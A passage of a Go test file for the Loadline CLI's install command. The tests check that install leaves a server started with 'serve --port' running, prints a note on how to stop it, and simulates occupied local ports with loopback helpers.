// often because the configured one cannot take a server, as Loadline's own
// refusal of a taken port advises. Install cannot tell whether a server can
// start on the configured port now, so it leaves that one where it is,
// whether or not it has anything to write, and says how to stop it.
func TestInstall_LeavesAServerStartedWithServePortWhereItIs(t *testing.T) {
	for _, tc := range []struct {
		name string
		// rewrite gives install something to write.
		rewrite bool
		// taken has another program on the configured port.
		taken bool
	}{
		{name: "nothing to write, the configured port free"},
		{name: "nothing to write, the configured port another program's", taken: true},
		{name: "something to write, the configured port another program's", rewrite: true, taken: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			setVersion(t, "0.1.1-test")
			cli.SetElevated(t, false)
			home, dir := sandbox(t, ownerSettings)
			if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
				t.Fatalf("the first install: %s", got.stderr)
			}
			cfg, err := config.Load(filepath.Join(home, "config.json"), home)
			if err != nil {
				t.Fatal(err)
			}
			if tc.taken {
				servertest.ServeOn(t, cfg.Port, http.NotFound)
			}
			if tc.rewrite {
				writeSettings(t, dir, ownerSettings)
			}
			chosen := servertest.Start(t, servertest.Ours(installToken(t, home)))
			holdHistoryGivenPort(t, home, chosen)
			noStarts(t)

			got := run(t, "install", "--config-dir", dir, "--yes")

			note := fmt.Sprintf("Note: the Loadline server on port %d was started with serve --port, and was left running; "+
				"while it runs, no server starts on the configured port %d. Stop it with loadline stop --port %d to let one start there.\n",
				chosen.Port, cfg.Port, chosen.Port)
			if got.code != 0 || got.stderr != "" || strings.Count(got.stdout, note) != 1 {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and, once, %q", got.code, got.stderr, got.stdout, note)
			}
			if n := chosen.StopsAsked(); n != 0 || !chosen.Answers() || exited(t, chosen.Process.PID()) {
				t.Errorf("the server started with serve --port was asked to stop %d times, or no longer runs; want it left running", n)
			}
		})
	}
}

// While a server started with serve --port holds the history, none starts on
// the configured port, whatever stops there. Install, which says so, leaves
// a demo there running, and does not wait for a server it cannot start.
func TestInstall_LeavesADemoAloneWhileAServePortServerHoldsTheHistory(t *testing.T) {
	cli.SetHandoverStartWait(t, 100*time.Millisecond)
	home, dir, demo := handOverHome(t, func(f *servertest.Server) { f.Demo = true })
	chosen := servertest.Start(t, servertest.Ours(installToken(t, home)))
	holdHistoryGivenPort(t, home, chosen)

	assertLeftRunning(t, dir, fmt.Sprintf("Note: the Loadline server on port %d was started with serve --port, and was left running; "+
		"while it runs, no server starts on the configured port %d. Stop it with loadline stop --port %d to let one start there.\n",
		chosen.Port, demo.Port, chosen.Port), demo, chosen)
}

// holdLock holds the history's lock in home, recorded as holder, until letGo
// is called or the test ends.
func holdLock(t *testing.T, home string, holder serverlock.Holder) (letGo func()) {
	t.Helper()
	lock, err := serverlock.Acquire(context.Background(), filepath.Join(home, "server.lock"), 0, nil)
	if err != nil {
		t.Errorf("Acquire: %v", err)
		return func() {}
	}
	if err := lock.Record(holder); err != nil {
		t.Errorf("Record: %v", err)
	}
	letGo = sync.OnceFunc(func() { _ = lock.Release() })
	t.Cleanup(letGo)
	return letGo
}

// hangUp has listener read each request and hang up without a byte, as a
// program with a protocol of its own does, until the test ends.
func hangUp(t *testing.T, listener net.Listener) {
	t.Helper()
	t.Cleanup(func() { _ = listener.Close() })
	go func() {
		for {
			conn, err := listener.Accept()
			if err != nil {
				return
			}
			go func() {
				defer func() { _ = conn.Close() }()
				_, _ = http.ReadRequest(bufio.NewReader(conn))
			}()
		}
	}()
}

// connectOutFrom has a program connect out from port, until the test ends. It
// has the port then, but does not listen there.
func connectOutFrom(t *testing.T, port int) {
	t.Helper()
	elsewhere, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = elsewhere.Close() })
	from := net.Dialer{LocalAddr: &net.TCPAddr{IP: net.IPv4(127, 0, 0, 1), Port: port}}
	conn, err := from.DialContext(t.Context(), "tcp", elsewhere.Addr().String())
	if err != nil {
		t.Fatalf("connect from port %d: %v", port, err)
	}
	t.Cleanup(func() { _ = conn.Close() })
}
